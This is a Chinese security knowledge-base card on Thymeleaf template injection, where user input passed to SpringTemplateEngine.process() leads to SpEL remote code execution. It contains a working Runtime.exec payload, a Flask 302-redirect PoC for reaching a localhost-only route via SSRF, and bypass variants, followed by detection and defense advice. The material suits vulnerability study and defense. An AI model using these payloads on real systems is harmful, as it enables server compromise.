---
id: web-generic-ssti-thymeleaf-process-user-input-template
title: Thymeleaf 模板注入：SpringTemplateEngine.process() 直接把请求参数当模板文本渲染，${...} SpEL 表达式执行任意命令
type: scenario
domain: web
path: web/generic/ssti
technique: thymeleaf-process-user-input-template-spel-rce
tags:
- web
- ssti
- thymeleaf
- spel
- java
- rce
- spring
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1047
  verified_at: '2026-12-10T16:54:58+08:00'
  notes: 已对照原文与全部13张图片核对：AdminController /getsites先校验request.getRemoteAddr()==127.0.0.1，再new SpringTemplateEngine().process(hostname,context)（图8/12调试器hostname为恶意模板、ipAddress=127.0.0.1）；URL编码payload解码为<a th:href="${''.getClass().forName('java.lang.Runtime').getRuntime().exec('calc')}" th:title='pepito'>与原文一致；图13计算器弹出证明RCE；依赖thymeleaf 3.0.15为目标环境版本非受影响区间，未填affected_versions正确；无source泄漏
url: /docs/web/generic/ssti/web-generic-ssti-thymeleaf-process-user-input-template/
draft: false
kb_aliases:
- process() 用户输入模板注入
- SpringTemplateEngine 模板注入
- Thymeleaf 字符串模板 RCE
- hostname 参数模板渲染
- 反射 Runtime exec 模板注入
---

## 一句话结论

当控制器把请求参数直接传给 `new SpringTemplateEngine().process(hostname, context)` 时，参数值整体被当作模板文本解析，其中的 `${...}` 交由 SpringEL 求值；攻击者提交 `<a th:href="${''.getClass().forName('java.lang.Runtime').getRuntime().exec('calc')}" th:title='x'>`（URL 编码后）即可在服务端执行任意命令。

## 原理

- **process() 的语义**：Thymeleaf 正常用法是 `process("模板名", context)`，由 TemplateResolver 按 prefix/suffix 加载模板文件；当第一个参数是模板文本本身（如用户输入）且没有可解析的模板名时，该字符串直接作为模板内容被解析，`${...}` 表达式随渲染求值。
- **SpEL 求值**：Spring 集成下 Thymeleaf 的 `${...}` 使用 SpringEL；SpEL 支持方法调用与类型引用，`''.getClass().forName('java.lang.Runtime')` 可反射加载任意类，`getRuntime().exec('calc')` 执行命令。`T(java.lang.Runtime)` 只是更短的写法，不是唯一路径。
- **为什么必须是模板上下文**：普通字符串拼接/响应不会解析 `${}`；只有进入模板引擎解析流程（process、模板片段、邮件模板等）才会触发表达式求值。
- **本例入口受限**：`/getsites` 先检查 `request.getRemoteAddr()` 是否为 `127.0.0.1`，攻击者通常需先用 SSRF 302 重定向之类的本机请求绕过（见关联），再投递模板 payload。
- **回显与执行**：`exec` 的返回值不会自动回显，但命令执行已成立；验证可用 `calc`、写文件或外带（DNS/HTTP）。

## 触发条件

- 代码把用户可控字符串传给模板引擎处理（`process(userInput, ...)`、模板预览、模板内容编辑、邮件模板等）。
- 模板引擎未启用表达式沙箱/限制（Thymeleaf + SpEL 默认无沙箱），且 `th:*` 属性会被处理（HTML 模式下通常如此）。
- 攻击者可访问该接口（若为仅本机接口，需配合 SSRF 302 重定向等绕过）。

## 利用步骤

1. 源码审计定位 sink：`SpringTemplateEngine.process(<用户输入>, context)`、或用户可控的模板文件/模板内容写入点。
2. 探测：提交 `hostname=${7*7}`，若返回 49 或渲染差异，确认表达式被求值。
3. 构造 RCE 模板：`<a th:href="${''.getClass().forName('java.lang.Runtime').getRuntime().exec('calc')}" th:title='pepito'>`，对整段做 URL 编码后放入参数。
4. 若接口只允许 127.0.0.1，先搭建 302 跳转服务，让 SSRF 以本机身份把编码后的 payload 作为参数传入。
5. 触发渲染，验证命令执行（进程出现、文件落地或回连）；无回显时改执行写文件/外带命令。

## PoC

```text
# 解码后的模板 payload（放入 hostname 参数）
<a th:href="${''.getClass().forName('java.lang.Runtime').getRuntime().exec('calc')}" th:title='pepito'>
```

```python
# URL 编码后的 payload，经 302 跳转投递到仅本机可访问的 /getsites
from flask import Flask, redirect

app = Flask(__name__)

@app.route('/', methods=['POST', 'GET'])
def login():
    exp = "%3c%61%20%74%68%3a%68%72%65%66%3d%22%24%7b%27%27%2e%67%65%74%43%6c%61%73%73%28%29%2e%66%6f%72%4e%61%6d%65%28%27%6a%61%76%61%2e%6c%61%6e%67%2e%52%75%6e%74%69%6d%65%27%29%2e%67%65%74%52%75%6e%74%69%6d%65%28%29%2e%65%78%65%63%28%27%63%61%6c%63%27%29%7d%22%20%74%68%3a%74%69%74%6c%65%3d%27%70%65%70%69%74%6f%27%3e"
    return redirect(f"http://127.0.0.1:8888/getsites?hostname={exp}")

if __name__ == '__main__':
    app.run(host="0.0.0.0", port=5000)
```

## 变体与关联

- **WAF 绕过**：`T()`/`Runtime` 关键字被拦时改用 `getClass().forName(...)` 反射、字符串拼接路径；可参照「Thymeleaf SSTI WAF 绕过：反射 + 文件读取」卡。
- **预处理语法**：若注入点在既有模板的表达式内而非整个模板文本，需使用 `__${...}__` 预处理绕过，或借助其他 Thymeleaf 表达式上下文。
- **其他入口**：模板文件写入（上传/编辑模板）后由引擎解析、邮件模板、CMS 模板预览，SSTI 本质相同。
- **关联**：仅本机可访问的该路由常由 SSRF 302 重定向绕过来源校验后到达；无回显时可用错误信息外带/回读路由等手法。

## 检测与防御

- 不要将用户输入作为模板文本传入 `process()`；模板名/模板内容应来自受控存储并做白名单。
- 使用 `SpringTemplateEngine` 的受限模式或改用不经表达式求值的渲染方式；无法避免时对输入做严格白名单（如仅允许域名/IP 字符）。
- 模板输入通常很罕见，可在代码审计/SAST 中把 `process(userInput` 类调用列为高危 sink。
- 检测：请求参数中出现 `${`、`th:`、`__${`、URL 编码后的对应字节；响应异常渲染/报错包含 SpEL 求值信息。
